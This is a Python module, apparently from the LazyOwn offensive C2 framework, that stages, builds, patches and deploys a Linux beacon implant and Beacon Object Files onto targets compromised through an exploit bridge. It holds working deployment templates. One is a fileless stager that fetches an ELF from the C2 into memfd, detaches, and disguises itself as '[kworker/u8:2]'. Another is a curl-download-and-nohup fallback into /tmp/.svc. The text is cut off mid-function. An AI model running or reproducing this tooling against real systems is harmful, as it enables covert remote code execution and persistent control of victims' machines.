"""BOF delivery through the lazyaddon beacon clients.

Beacon Object Files discovered in ``bofs/*.yaml`` travel to the target
exactly as their declaring lazyaddon client describes:

- ``beacon`` (Windows COFF BOFs): the ``bof:url`` command is queued for a
  connected Windows beacon; it downloads the object from the C2
  ``/bof/<name>`` endpoint (raw base64 object, the upstream wire format)
  and runs it through COFFLoader.
- ``blacksandbeacon`` (Linux ELF BOFs): the ``bof:url`` command is queued
  identically; the beacon downloads the position-independent ELF object
  and runs it through its ``RunELF`` loader with the datap argument API.

This module owns the client articulation: it reads the lazyaddon manifests
to compute install paths and staged binaries, stages BOF objects, builds
the delivery command, pushes it to the C2, deploys the client beacon on a
target reached through the atomic exploit bridge, and collects results
from the beacon history. CLI, loop and chains all call these functions.

Contracts:
    - ``BofDeliveryConfig``: paths, timeouts and HTTP knobs.
    - ``queue_to_beacon``: authenticated C2 push (single shared helper).
    - ``stage_bof`` / ``stage_client``: staging of BOF objects and the
      client beacon binary.
    - ``deploy_client``: deliver the beacon binary onto a target with a
      live atomic session and wait for the first check-in.
    - ``run_bof``: queue one BOF command and optionally wait for output.
    - ``recent_beacons``: snapshot of beacons seen by the C2.
"""

from __future__ import annotations

import base64
import json
import logging
import os
import re
import secrets
import shlex
import shutil
import ssl
import time
import urllib.error
import urllib.parse
import urllib.request
from dataclasses import dataclass, field
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

import yaml

from modules.beacon_config_builder import generate_bof_execution_command, sanitize_client_id
from modules.bof_registry import (
    BofMarketplace,
    stage_entry_bof,
)

log = logging.getLogger("bof_delivery")

BASE_DIR = Path(__file__).resolve().parent.parent
ADDONS_DIR = BASE_DIR / "lazyaddons"
_C2_LAB_AUTH_FILE = "c2_lab.json"
_FALLBACK_OPERATOR = ("LazyOwn", "LazyOwn")
DEFAULT_SESSIONS_DIR = BASE_DIR / "sessions"
BOF_STAGING_SUBDIR = "temp_uploads/bofs"
BOF_URL_SEGMENT = "bof"
DEFAULT_TIMEOUT_S = 30.0
DEPLOY_WAIT_DEFAULT_S = 45.0
HTTP_TIMEOUT_S = 10.0
_POLL_INTERVAL_S = 1.0
_HANDOFF_PROBE_PREFIX = "__LZ_HANDOFF_"
_CLIENT_LOCAL_PATHS: dict[str, str] = {
    "blacksandbeacon": "temp_uploads/blacksandbeacon",
}
_CLIENT_CONFIG_NAMES: dict[str, str] = {
    "blacksandbeacon": "blacksandbeacon_config",
}
_CHECKOUT_CONFIG_RELPATHS: dict[str, tuple[str, ...]] = {
    "blacksandbeacon": ("build/config.json",),
}
_POLL_URI_SEGMENT = "/command/"
_DEFAULT_BEACON_CLIENT_ID = "linux_beacon"
_FILELESS_STAGER_SCRIPT = """import os,ssl,urllib.request,json
u=os.environ["BSB_STAGE_URL"].rstrip("/")
c=ssl._create_unverified_context()
g=lambda p:urllib.request.urlopen(urllib.request.Request(u+p),context=c).read()
e=g("/s/blacksandbeacon");n=g("/s/blacksandbeacon_config")
assert e[:4]==b"\\x7fELF";json.loads(n)
b=os.memfd_create("",0);os.write(b,e)
f=os.memfd_create("",0);os.write(f,n)
if os.fork():os._exit(0)
os.setsid()
v=os.open("/dev/null",os.O_WRONLY)
os.dup2(v,0);os.dup2(v,1);os.dup2(v,2)
os.execve("/proc/self/fd/%d"%b,["[kworker/u8:2]"],dict(os.environ,BSB_CONFIG="/proc/self/fd/%d"%f))
"""
_FILELESS_STAGER_B64 = base64.b64encode(_FILELESS_STAGER_SCRIPT.encode()).decode()
_STAGE_PAYLOAD_RELPATH = "c2/stage_payload.py"


def _stage_payload_b64(external_root: str = "external/.exploit") -> str | None:
    """Return the upstream diskless stager as base64, when available.

    The upstream stager (``c2/stage_payload.py`` inside the
    blacksandbeacon checkout) speaks the token-gated ``/stage/`` contract,
    so the fallback chain prefers it whenever the checkout exists.

    Args:
        external_root: Checked-out beacon repositories root.

    Returns:
        Base64 of the stager script, or None when the checkout is absent.
    """
    path = Path(BASE_DIR) / external_root / "blacksandbeacon" / _STAGE_PAYLOAD_RELPATH
    try:
        source = path.read_bytes()
    except OSError:
        return None
    if b"BSB_STAGE_TOKEN" not in source:
        return None
    return base64.b64encode(source).decode()


_FILELESS_STAGE_TEMPLATES: list[str] = [
    # 1. Upstream diskless stager: token-gated /stage/ endpoints,
    #    AES-CFB + HMAC under HKDF(token), self-signed TLS accepted.
    "echo {stage_payload_b64} | base64 -d | "
    "BSB_STAGE_URL='https://{lhost}:{c2_port}' BSB_STAGE_TOKEN='{stage_token}' "
    "BSB_STAGE_INSECURE_TLS=1 python3 -",
    # 2. Raw /s/ channel: tokenless memfd loader over the implant-stage
    #    files (binary + runtime config staged by stage_client).
    "echo {stager_b64} | base64 -d | BSB_STAGE_URL='https://{lhost}:{c2_port}' python3 -",
    # 3. Last resort: disk-based bootstrap (visible, but works without
    #    python3-friendliness concerns beyond curl).
    "curl -sk https://{lhost}:{c2_port}/s/blacksandbeacon -o /tmp/.svc ; "
    "curl -sk https://{lhost}:{c2_port}/s/blacksandbeacon_config -o /tmp/config.json ; "
    "chmod 0755 /tmp/.svc && (nohup /tmp/.svc > /dev/null 2>&1 &)",
]
_DEPLOY_COMMANDS: dict[str, list[str]] = {
    "blacksandbeacon": _FILELESS_STAGE_TEMPLATES,
}
_DEPLOY_ATTEMPT_WAIT_S = 8.0


@dataclass
class BofDeliveryConfig:
    """Centralised knobs for the delivery service.

    Attributes:
        sessions_dir: Root of the default payload state.
        addons_dir: Lazyaddon manifest directory.
        external_root: Checked-out beacon repositories root.
        c2_host: Local C2 bind host for authenticated API calls.
        request_timeout: Wall-clock limit for one HTTP call.
        max_records: Cap for one result read.
    """

    sessions_dir: Path = field(default_factory=lambda: DEFAULT_SESSIONS_DIR)
    addons_dir: Path = field(default_factory=lambda: ADDONS_DIR)
    external_root: str = "external/.exploit"
    c2_host: str = "127.0.0.1"
    request_timeout: float = HTTP_TIMEOUT_S
    max_records: int = 50


@dataclass(frozen=True)
class ClientAddon:
    """One lazyaddon beacon client resolved from its YAML manifest.

    Attributes:
        name: addon name (``beacon`` or ``blacksandbeacon``).
        install_path: relative checkout path under ``external/.exploit``.
        repo_url: git repository.
        staged_binary: sessions-relative staged client binary path.
        os_family: target platform of the client.
    """

    name: str
    install_path: str
    repo_url: str
    staged_binary: str
    os_family: str


def load_client_addon(client: str, config: BofDeliveryConfig | None = None) -> ClientAddon:
    """Resolve one beacon client lazyaddon manifest.

    Args:
        client: Lazyaddon name (``beacon`` or ``blacksandbeacon``).
        config: Optional delivery configuration override.

    Returns:
        The resolved :class:`ClientAddon`.

    Raises:
        ValueError: Unknown client name or malformed manifest.
    """
    cfg = config or BofDeliveryConfig()
    name = (client or "").strip().lower()
    allowed = ("beacon", "blacksandbeacon", "blacksandbeacon_bof")
    if name not in allowed:
        raise ValueError(f"unknown BOF beacon client: {client!r} (expected: {', '.join(allowed)})")
    manifest_path = Path(cfg.addons_dir) / f"{name}.yaml"
    try:
        with open(manifest_path, "r", encoding="utf-8") as handle:
            data = yaml.safe_load(handle) or {}
    except Exception as exc:
        raise ValueError(f"client addon {name!r} unreadable: {exc}") from exc
    tool = data.get("tool") if isinstance(data, dict) else None
    if not isinstance(tool, dict):
        raise ValueError(f"client addon {name!r} has no tool section")
    install_path = str(tool.get("install_path", "") or "").strip()
    if not install_path or install_path.startswith("/") or ".." in Path(install_path).parts:
        raise ValueError(f"client addon {name!r} install_path unsafe: {install_path!r}")
    staged = _CLIENT_LOCAL_PATHS.get(name, "")
    os_family = str(data.get("os", "any")).strip().lower()
    return ClientAddon(
        name=name,
        install_path=install_path,
        repo_url=str(tool.get("repo_url", "") or "").strip(),
        staged_binary=staged,
        os_family=os_family,
    )


def staging_dir(config: BofDeliveryConfig | None = None) -> Path:
    """Return (and create) the BOF staging directory.

    Args:
        config: Optional delivery configuration override.

    Returns:
        The ``sessions/temp_uploads/bofs`` directory path.
    """
    cfg = config or BofDeliveryConfig()
    path = Path(cfg.sessions_dir) / BOF_STAGING_SUBDIR
    path.mkdir(parents=True, exist_ok=True)
    return path


def stage_bof(name: str, config: BofDeliveryConfig | None = None) -> str | None:
    """Stage one catalog BOF for delivery through its client.

    Args:
        name: Catalog BOF name (matches a ``bofs/*.yaml`` name).
        config: Optional delivery configuration override.

    Returns:
        The staged path, or None when nothing compiled is available.
    """
    cfg = config or BofDeliveryConfig()
    marketplace = BofMarketplace(sessions_dir=str(Path(cfg.sessions_dir)))
    try:
        entry = marketplace.catalog.get(name)
    except KeyError as exc:
        raise KeyError(str(exc)) from exc
    return stage_entry_bof(entry, sessions_dir=str(Path(cfg.sessions_dir)))


def beacon_runtime_config(
    client: str,
    client_id: str,
    config: BofDeliveryConfig | None = None,
    payload: dict[str, Any] | None = None,
) -> dict[str, Any]:
    """Build the C2-aligned beacon runtime configuration.

    The configuration mirrors the lazyaddon example but rewires every
    endpoint onto the LazyOwn C2 contract: the poll URL becomes
    ``{c2.url}{uri}{client_id}`` on ``/command/``, the result report
    posts to the same ``/command/<client_id>`` route, and the AES key
    matches the C2's on-disk ``sessions/key.aes``. HMAC can stay enabled
    on the C2 only when the client signs requests; the packaged Linux
    client does not, so the operator payload must carry
    ``c2_require_beacon_hmac: false`` for this client.

    Args:
        client: Lazyaddon client name.
        client_id: Beacon client id the session will poll with.
        config: Optional delivery configuration override.
        payload: Optional payload.json mapping override (tests).

    Returns:
        A config dict ready for ``json.dump`` next to the beacon binary.

    Raises:
        ValueError: Malformed client id or missing AES key.
    """
    from core.config import load_payload

    cfg = config or BofDeliveryConfig()
    data = payload if payload is not None else load_payload()
    clean_id = sanitize_client_id(client_id)
    lhost = str(data.get("c2_bind_address", "") or "").strip()
    if lhost in ("", "0.0.0.0", "::", "*"):
        lhost = str(data.get("lhost", "127.0.0.1"))
    c2_port = str(data.get("c2_port", "4444"))
    url = f"https://{lhost}:{c2_port}"
    key_path = Path(cfg.sessions_dir) / "key.aes"
    if not key_path.is_file():
        raise ValueError(f"missing C2 AES key at {key_path} (boot the C2 once to generate it)")
    key_hex = key_path.read_bytes().hex()
    return {
        "c2": {
            "url": url,
            "uri": _POLL_URI_SEGMENT,
            "client_id": clean_id,
            "port": int(c2_port) if c2_port.isdigit() else 4444,
            "report_uri": f"{_POLL_URI_SEGMENT}{clean_id}",
            "log_dir": "sessions/logs",
            "upload_dir": "sessions/uploads",
        },
        "crypto": {
            "master_key_hex": key_hex,
            "aes_key_hex": key_hex,
            "mode": "cfb",
            "replay_window_seconds": 300,
        },
        "timing": {
            "sleep_seconds": 6,
            "jitter_percent": 20,
            "curl_timeout_seconds": 10,
            "curl_connect_timeout_seconds": 5,
        },
        "network": {
            "user_agents": [
                "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
                "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/120.0",
                "Mozilla/5.0 (Linux; Android 10; SM-G973F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Firefox/120.0",
            ],
            "verify_tls": False,
        },
        # Desktop captures (bof desktop_vnc snap) stream base64 through
        # the captured output; 256 KiB keeps a half-scale RLE frame intact.
        "bof": {"download_chunk_size": 4096, "output_buffer_size": 262144},
        "backoff": {"base_seconds": 6, "max_seconds": 300},
    }


def write_client_config(
    client: str,
    client_id: str,
    config: BofDeliveryConfig | None = None,
    payload: dict[str, Any] | None = None,
) -> list[str]:
    """Write the generated runtime config into the addon checkout and staging dir.

    Args:
        client: Lazyaddon client name.
        client_id: Beacon client id.
        config: Optional delivery configuration override.
        payload: Optional payload.json mapping override (tests).

    Returns:
        Paths written (checkout config plus the staged config copy).

    Raises:
        ValueError: Unknown client or missing checkout.
    """
    cfg = config or BofDeliveryConfig()
    addon = load_client_addon(client, cfg)
    config_names = _CLIENT_CONFIG_NAMES.get(addon.name)
    relpaths = _CHECKOUT_CONFIG_RELPATHS.get(addon.name)
    if not config_names or not relpaths:
        return []
    document = beacon_runtime_config(addon.name, client_id, cfg, payload)
    checkout = Path(BASE_DIR) / addon.install_path
    if not checkout.is_dir():
        raise ValueError(f"client checkout missing: {checkout}")
    written: list[str] = []
    for relpath in relpaths:
        target = checkout / relpath
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(json.dumps(document, indent=2), encoding="utf-8")
        written.append(str(target))
    staged = Path(cfg.sessions_dir) / "temp_uploads" / config_names
    staged.write_text(json.dumps(document, indent=2), encoding="utf-8")
    written.append(str(staged))
    return written


def stage_client(
    client: str,
    config: BofDeliveryConfig | None = None,
    payload: dict[str, Any] | None = None,
) -> str:
    """Compile and stage a beacon client through its lazyaddon tool.

    Runs the addon ``tool.execute_command`` from the addon install path
    with the shared safe shell primitive, then rewrites the checkout
    runtime config to the LazyOwn C2 contract so the staged binary checks
    in with the operator's endpoints and key on first run.

    Args:
        client: Lazyaddon client name.
        config: Optional delivery configuration override.
        payload: Optional payload.json mapping override (tests).

    Returns:
        The staged binary path (sessions-relative).

    Raises:
        ValueError: Unknown client or missing staged binary after the run.
    """
    from core.config import load_payload
    from core.safe_exec import safe_run_shell

    cfg = config or BofDeliveryConfig()
    data = payload if payload is not None else load_payload()
    addon = load_client_addon(client, cfg)
    checkout = Path(BASE_DIR) / addon.install_path
    if not checkout.is_dir():
        raise ValueError(f"client checkout missing: {checkout} (run the {addon.name} lazyaddon install first)")
    with open(Path(cfg.addons_dir) / f"{addon.name}.yaml", "r", encoding="utf-8") as handle:
        manifest = yaml.safe_load(handle) or {}
    tool = manifest.get("tool") or {}
    execute_command = str(tool.get("execute_command", "") or "").strip()
    if not execute_command:
        raise ValueError(f"client addon {addon.name!r} declares no execute_command")
    result = safe_run_shell(
        execute_command,
        allow=True,
        reason=f"stage BOF client {addon.name} for delivery",
        timeout=600,
        cwd=str(checkout),
    )
    if result.returncode != 0:
        log.warning("stage_client %s exited %s", addon.name, result.returncode)
    if result.stdout:
        log.info("stage_client %s: %s", addon.name, result.stdout[-400:])
    _build_portable_beacon(addon, cfg)
    _apply_upstream_report_patch(addon, cfg)
    client_id = str(data.get("beacon_client_id", "") or _DEFAULT_BEACON_CLIENT_ID).strip() or _DEFAULT_BEACON_CLIENT_ID
    try:
        write_client_config(addon.name, client_id, cfg, data)
    except ValueError as exc:
        if key_missing_from_error(exc):
            raise
        log.warning("client config not written: %s", exc)
    staged = _CLIENT_LOCAL_PATHS.get(addon.name)
    if staged is None:
        return ""
    staged_path = Path(cfg.sessions_dir) / staged
    if not staged_path.is_file():
        raise ValueError(f"no client binary staged for {addon.name!r}: expected {staged_path}")
    _raw_stage_for_implant_serving(addon.name, staged_path, cfg)
    return str(staged_path)


def _docker_container_for_ip(target: str) -> str:
    """Resolve the running container id that owns a docker IP.

    Args:
        target: IP address of a docker-networked lab host.

    Returns:
        Container name, or "" when the host is not a docker container.
    """
    if not target:
        return ""
    argv = [
        "docker",
        "ps",
        "--format",
        "{{.ID}}",
    ]
    try:
        from core.safe_exec import safe_run_argv

        listing = safe_run_argv(argv, timeout=20)
        if listing.returncode != 0:
            return ""
        for cid in (listing.stdout or "").split():
            probe = safe_run_argv(
                [
                    "docker",
                    "inspect",
                    "-f",
                    "{{range .NetworkSettings.Networks}}{{.IPAddress}} {{end}}",
                    cid,
                ],
                timeout=20,
            )
            if target in (probe.stdout or "").split():
                return cid.strip()
    except Exception as exc:
        log.debug("container lookup for %s failed: %s", target, exc)
    return ""


def _build_beacon_in_container(addon: ClientAddon, config: BofDeliveryConfig, target: str) -> bool:
    """Build the beacon inside the target container with its own toolchain.

    A binary built with the target's own compiler/loader runs on that
    userland unconditionally (old glibc, 32-bit distros). The source
    checkout is copied in, compiled with the same gcc recipe the Makefile
    uses, and the result is staged through the normal delivery path.

    Args:
        addon: Loaded client addon.
        config: Delivery configuration holding the sessions root.
        target: Victim address (docker container IP).

    Returns:
        True when the in-container binary was built and staged.
    """
    from core.safe_exec import safe_run_argv, safe_run_shell

    container = _docker_container_for_ip(target)
    if not container:
        return False
    checkout = (Path(BASE_DIR) / addon.install_path).resolve()
    if not checkout.is_dir():
        return False
    probe = safe_run_argv(["docker", "exec", container, "gcc", "-dumpversion"], timeout=30)
    if probe.returncode != 0:
        log.debug("in-container build skipped: no gcc in %s", container)
        return False
    tag = f"lz_bsb_src_{int(time.time())}"
    archive = checkout / "build" / f"{tag}.tgz"
    try:
        checkout.mkdir(parents=True, exist_ok=True)
        result = safe_run_shell(
            f"tar czf {shlex.quote(str(archive))} --exclude build --exclude .git .",
            allow=True,
            reason="pack beacon sources for in-container build",
            cwd=str(checkout),
            timeout=120,
        )
        if result.returncode != 0 or not archive.is_file():
            return False
        push = safe_run_argv(["docker", "cp", str(archive), f"{container}:/tmp/"], timeout=60)
        if push.returncode != 0:
            return False
        build_cmd = (
            "mkdir -p /tmp/bsb && cd /tmp/bsb && tar xzf /tmp/{tag}.tgz && "
            "mkdir -p build && "
            "gcc -std=gnu99 -Wall -O2 -I include -I beacons/v1 "
            "-o build/beacon beacons/v1/beacon.c include/config.c include/aes.c "
            "include/aes_cfb.c include/cJSON.c include/beacon_common.c "
            "-rdynamic -lcurl -lssl -lcrypto"
        ).format(tag=tag)
        build = safe_run_argv(
            ["docker", "exec", container, "sh", "-c", build_cmd],
            timeout=600,
        )
        if build.returncode != 0:
            log.debug("in-container beacon build failed: %s", (build.stderr or "")[-300:])
            return False
        pull = safe_run_argv(
            ["docker", "cp", f"{container}:/tmp/bsb/build/beacon", str(checkout / "build" / "beacon")],
            timeout=60,
        )
        if pull.returncode != 0:
            return False
    finally:
        try:
            archive.unlink(missing_ok=True)
        except OSError:
            pass
    staged_path = Path(config.sessions_dir) / _CLIENT_LOCAL_PATHS[addon.name]
    try:
        shutil.copy2(checkout / "build" / "beacon", staged_path)
    except OSError as exc:
        log.warning("in-container beacon staged copy failed: %s", exc)
        return False
    log.info("%s beacon built inside %s and staged (%s)", addon.name, container, staged_path)
    return True


def _build_portable_beacon(addon: ClientAddon, config: BofDeliveryConfig) -> bool:
    """Build the beacon as a static musl binary when docker is available.

    Host toolchains link the beacon against the operator glibc; old
    targets (Metasploitable 2, glibc 2.7) cannot run those binaries. A
    static musl build inside an alpine container runs on any Linux
    userland. Falls back silently to whatever the addon/host toolchain
    already produced.

    Args:
        addon: Loaded client addon.
        config: Delivery configuration holding the sessions root.

    Returns:
        True when the portable binary was built and staged.
    """
    from core.safe_exec import safe_run_shell

    checkout = (Path(BASE_DIR) / addon.install_path).resolve()
    if not checkout.is_dir():
        return False
    checkout_quoted = shlex.quote(str(checkout))
    result = safe_run_shell(
        f"docker run --rm -v {checkout_quoted}:/src -w /src alpine:latest sh -c "
        f"'apk add --no-cache build-base curl-dev openssl-dev >/dev/null 2>&1 && "
        f'make beacon LDFLAGS="-static -lcurl -lssl -lcrypto" >/dev/null 2>&1 && '
        f"strip build/beacon'",
        allow=True,
        reason=f"build static {addon.name} beacon for old-glibc targets",
        timeout=900,
    )
    if result.returncode != 0:
        log.debug("portable beacon build skipped: %s", (result.stderr or "")[-200:])
        return False
    staged_path = Path(config.sessions_dir) / _CLIENT_LOCAL_PATHS[addon.name]
    try:
        shutil.copy2(checkout / "build" / "beacon", staged_path)
    except OSError as exc:
        log.warning("portable beacon staged copy failed: %s", exc)
        return False
    log.info("portable %s beacon built and staged (%s)", addon.name, staged_path)
    return True


def _raw_stage_for_implant_serving(addon_name: str, binary_path: Path, config: BofDeliveryConfig) -> None:
    """Copy the staged client into ``sessions/`` so ``/s/<name>`` serves it.

    The raw ``/s/`` route serves only the fixed implant-stage file names;
    it is the bootstrap channel the beacon itself downloads its binary
    and runtime config from before the encrypted beacon protocol works.

    Args:
        addon_name: Client addon name.
        binary_path: Staged binary path under ``sessions/temp_uploads/``.
        config: Delivery configuration holding the sessions root.
    """
    config_name = _CLIENT_CONFIG_NAMES.get(addon_name)
    if not config_name:
        return
    try:
        shutil.copy2(binary_path, Path(config.sessions_dir) / addon_name)
        config_file = Path(config.sessions_dir) / "temp_uploads" / config_name
        if config_file.is_file():
            shutil.copy2(config_file, Path(config.sessions_dir) / config_name)
    except OSError as exc:
        log.warning("raw stage copy failed: %s", exc)


_PATCH_SOURCE_RELPATH = "beacons/v1/beacon.c"
_PATCH_AES_RELPATH = "include/aes_cfb.c"
_PATCH_AES_MARKER = "EVP_CIPHER_CTX_new"
_PATCH_AES_BEGIN = "#include <openssl/evp.h>\n#include <stdlib.h>"
_PATCH_AES_HEADER = '#include "aes.h"\n#include <stdlib.h>'
_PATCH_ORIGINAL = r"""            size_t base_len = strlen(report_url);
            size_t b64_len = strlen(b64_resp);
            size_t enc_len = 0;
            char *b64_encoded = url_encode(b64_resp, b64_len, &enc_len);
            if (b64_encoded && base_len + enc_len + 1 <= sizeof(report_url)) {
                memcpy(report_url + base_len, b64_encoded, enc_len);
                report_url[base_len + enc_len] = '\0';
                http_response_t resp = https_request(cfg, report_url, "POST", NULL);
                free(resp.data);
                free(b64_encoded);
            }
            free(b64_resp);
"""

_PATCH_REPLACEMENT = """            /* Pathable C2 (/command/<client_id>) matches the client id
             * from the route, so the encrypted payload must travel in
             * the POST body, never appended to the URL segment. */
            http_response_t resp = https_request(cfg, report_url, "POST", b64_resp);
            free(resp.data);
            free(b64_resp);
"""


def _apply_upstream_report_patch(addon: ClientAddon, config: BofDeliveryConfig) -> bool:
    """Keep the client beacon on the C2 wire protocol.

    Two upstream fixes are applied idempotently after every stage run
    (the addon's ``execute_command`` re-resets the checkout each time):

    1. Report bodies travel as POST data (never appended to the URL
       segment), so the C2 matches the report to the beacon client id.
    2. AES-256-CFB runs through OpenSSL EVP so multi-block commands
       decrypt identically to the python ``cryptography`` C2 (the
       in-repo trivial-CFB variant disagrees past the first block).

    An already-patched (or upstream-fixed) checkout is left untouched.

    Args:
        addon: Resolved client addon.
        config: Delivery configuration override.

    Returns:
        True when any patch was applied and the client rebuilt.
    """
    if addon.name != "blacksandbeacon":
        return False
    from core.safe_exec import safe_run_shell

    checkout = Path(BASE_DIR) / addon.install_path
    touched = False
    source_path = checkout / _PATCH_SOURCE_RELPATH
    try:
        source = source_path.read_text(encoding="utf-8", errors="replace")
    except OSError as exc:
        log.warning("client source unreadable at %s: %s", source_path, exc)
        return False
    if '"POST", b64_resp)' not in source and _PATCH_ORIGINAL in source:
        touched = True
        source_path.write_text(source.replace(_PATCH_ORIGINAL, _PATCH_REPLACEMENT, 1), encoding="utf-8")
        log.info("report-body patch applied (%s)", source_path)
    elif '"POST", b64_resp)' in source:
        log.info("client source already reports via body (%s)", source_path)
    else:
        log.warning("report patch skipped: source drifted at %s", source_path)
    aes_path = checkout / _PATCH_AES_RELPATH
    try:
        aes_source = aes_path.read_text(encoding="utf-8", errors="replace")
    except OSError as exc:
        log.warning("aes source unreadable at %s: %s", aes_path, exc)
        return False
    if _PATCH_AES_MARKER not in aes_source and _PATCH_AES_HEADER in aes_source:
        marker = (
            "unsigned char* aes256_cfb_encrypt(const unsigned char* key, const unsigned char* iv,\n"
            "                                  const unsigned char* plaintext, size_t len, int* out_len) {\n"
            "    struct AES_ctx ctx;\n"
        )
        start = aes_source.index(marker)
        tail_marker = "unsigned char* aes256_cfb_decrypt(const unsigned char* key, const unsigned char* iv,"
        end = aes_source.index(tail_marker)
        header = aes_source[:start]
        comment = "\n".join(
            line
            for line in header.splitlines()
            if line.startswith("/*") or line.startswith(" *") or line.startswith(" */")
        )
        helper = (
            "\n/* Shared AES-256-CFB primitive (OpenSSL EVP) — mirrors the CFB128\n"
            " * implementation the python C2 uses, so multi-block payloads decrypt\n"
            " * identically on both ends. */\n"
            "static unsigned char* _bsb_evp_crypt(const unsigned char* key, const unsigned char* iv,\n"
            "                                     const unsigned char* data, size_t len, int* out_len,\n"
            "                                     int encrypt_mode) {\n"
            "    EVP_CIPHER_CTX* ctx = EVP_CIPHER_CTX_new();\n"
            "    if (!ctx) return NULL;\n"
            "    unsigned char* buffer = (unsigned char*)malloc(len + 2);\n"
            "    if (!buffer) { EVP_CIPHER_CTX_free(ctx); return NULL; }\n"
            "    int outl = 0, outl2 = 0;\n"
            "    int ok = encrypt_mode\n"
            "        ? (EVP_EncryptInit_ex(ctx, EVP_aes_256_cfb(), NULL, key, iv) == 1\n"
            "           && EVP_EncryptUpdate(ctx, buffer, &outl, data, (int)len) == 1\n"
            "           && EVP_EncryptFinal_ex(ctx, buffer + outl, &outl2) == 1)\n"
            "        : (EVP_DecryptInit_ex(ctx, EVP_aes_256_cfb(), NULL, key, iv) == 1\n"
            "           && EVP_DecryptUpdate(ctx, buffer, &outl, data, (int)len) == 1\n"
            "           && EVP_DecryptFinal_ex(ctx, buffer + outl, &outl2) == 1);\n"
            "    EVP_CIPHER_CTX_free(ctx);\n"
            "    if (!ok) { free(buffer); return NULL; }\n"
            "    *out_len = outl + outl2;\n"
            "    return buffer;\n"
            "}\n\n"
        )
        enc_replacement = (
            "unsigned char* aes256_cfb_encrypt(const unsigned char* key, const unsigned char* iv,\n"
            "                                  const unsigned char* plaintext, size_t len, int* out_len) {\n"
            "    return _bsb_evp_crypt(key, iv, plaintext, len, out_len, 1);\n"
            "}\n\n"
        )
        dec_replacement = (
            "unsigned char* aes256_cfb_decrypt(const unsigned char* key, const unsigned char* iv,\n"
            "                                  const unsigned char* ciphertext, size_t len, int* out_len) {\n"
            "    unsigned char* plaintext = _bsb_evp_crypt(key, iv, ciphertext, len, out_len, 0);\n"
            "    if (plaintext) plaintext[*out_len] = '\\0';\n"
            "    return plaintext;\n"
            "}\n"
        )
        comment = "\n/*\n * aes_cfb.c - AES-256-CFB encrypt/decrypt routed through OpenSSL EVP.\n *\n * Public API:\n *   unsigned char* aes256_cfb_encrypt(key, iv, plain, len, &out_len);\n *   unsigned char* aes256_cfb_decrypt(key, iv, cipher, len, &out_len);\n *\n * Both return a malloc'd buffer the caller must free.\n */\n"
        aes_source = (
            "#include <openssl/evp.h>\n#include <stdlib.h>\n" + comment + helper + enc_replacement + dec_replacement
        )
        touched = True
        aes_path.write_text(aes_source, encoding="utf-8")
        log.info("AES EVP patch applied (%s)", aes_path)
    elif "CFB-128 mode used by the Python C2" in aes_source:
        log.info("upstream AES is already CFB-128 python-compatible (%s)", aes_path)
    else:
        log.info("aes source already EVP-based (%s)", aes_path)
    touched = _apply_compat_patch(checkout) or touched
    if not touched:
        return False
    rebuild = safe_run_shell(
        "make beacon-v1 && install -m 0755 build/beacon-v1 build/beacon",
        allow=True,
        reason=f"rebuild {addon.name} with the wire-protocol patches",
        timeout=600,
        cwd=str(checkout),
    )
    if rebuild.returncode != 0:
        log.warning("client rebuild failed: %s", (rebuild.stderr or "")[-300:])
        return False
    if _build_portable_beacon(addon, config):
        log.info("rebuilt %s with the wire-protocol patches (static build)", addon.name)
        return True
    staged_path = Path(config.sessions_dir) / _CLIENT_LOCAL_PATHS[addon.name]
    try:
        shutil.copy2(checkout / "build" / "beacon", staged_path)
    except OSError as exc:
        log.warning("re-staged copy failed: %s", exc)
    log.info("rebuilt %s with the wire-protocol patches", addon.name)
    return True


_COMPAT_SOURCE_RELPATH = "include/beacon_common.c"
_COMPAT_MARKER = "BSB_OLD_LIBCURL_COMPAT"
_COMPAT_ASM_RE = re.compile(
    r"    asm volatile\(\"mov %%rsp, %%rax.*?\n                 : \"rax\", \"rcx\", \"rdx\", \"rsi\", \"rdi\", \"r8\", \"r9\", \"r10\", \"r11\", \"xmm0\", \"xmm1\",\n"
    r"                   \"xmm2\", \"xmm3\", \"xmm4\", \"xmm5\", \"xmm6\", \"xmm7\", \"memory\", \"cc\"\);",
    re.DOTALL,
)
_COMPAT_ASM_64 = r"""#if defined(__x86_64__)
    asm volatile("mov %%rsp, %%rax\n\t"
                 "and $-16, %%rsp\n\t"
                 "sub $16, %%rsp\n\t"
                 "mov %%rax, 8(%%rsp)\n\t"
                 "mov %0, %%rdi\n\t"
                 "mov %1, %%rsi\n\t"
                 "xor %%eax, %%eax\n\t"
                 "call *%2\n\t"
                 "mov 8(%%rsp), %%rax\n\t"
                 "mov %%rax, %%rsp\n\t"
                 :
                 : "r"(args), "r"(arglen), "r"(func)
                 : "rax", "rcx", "rdx", "rsi", "rdi", "r8", "r9", "r10", "r11", "memory", "cc");
#elif defined(__i386__)
    asm volatile("mov %%esp, %%eax\n\t"
                 "and $-16, %%esp\n\t"
                 "sub $16, %%esp\n\t"
                 "mov %%eax, 8(%%esp)\n\t"
                 "push %2\n\t"
                 "push %1\n\t"
                 "call *%0\n\t"
                 "add $8, %%esp\n\t"
                 "mov 8(%%esp), %%eax\n\t"
                 "mov %%eax, %%esp\n\t"
                 :
                 : "r"(func), "g"(arglen), "g"(args)
                 : "eax", "ecx", "edx", "esi", "edi", "memory", "cc");
#else
    func(args, arglen);
#endif"""


def _apply_compat_patch(checkout: Path) -> bool:
    """Apply the old-toolchain compatibility guards to beacon_common.c.

    Idempotent per checkout reset: guards the two curl options absent
    from libcurl 0.9.8-era builds and makes the BOF-call stack-alignment
    asm architecture-aware so the beacon also builds on 32-bit
    userlands with gcc 4.x.

    Args:
        checkout: Beacon repository root.

    Returns:
        True when the source was modified.
    """
    source_path = checkout / _COMPAT_SOURCE_RELPATH
    try:
        source = source_path.read_text(encoding="utf-8", errors="replace")
    except OSError as exc:
        log.warning("compat source unreadable at %s: %s", source_path, exc)
        return False
    if _COMPAT_MARKER in source:
        return False
    touched = False
    if "        curl_easy_setopt(curl, CURLOPT_PINNEDPUBLICKEY, pin_buf);" in source:
        source = source.replace(
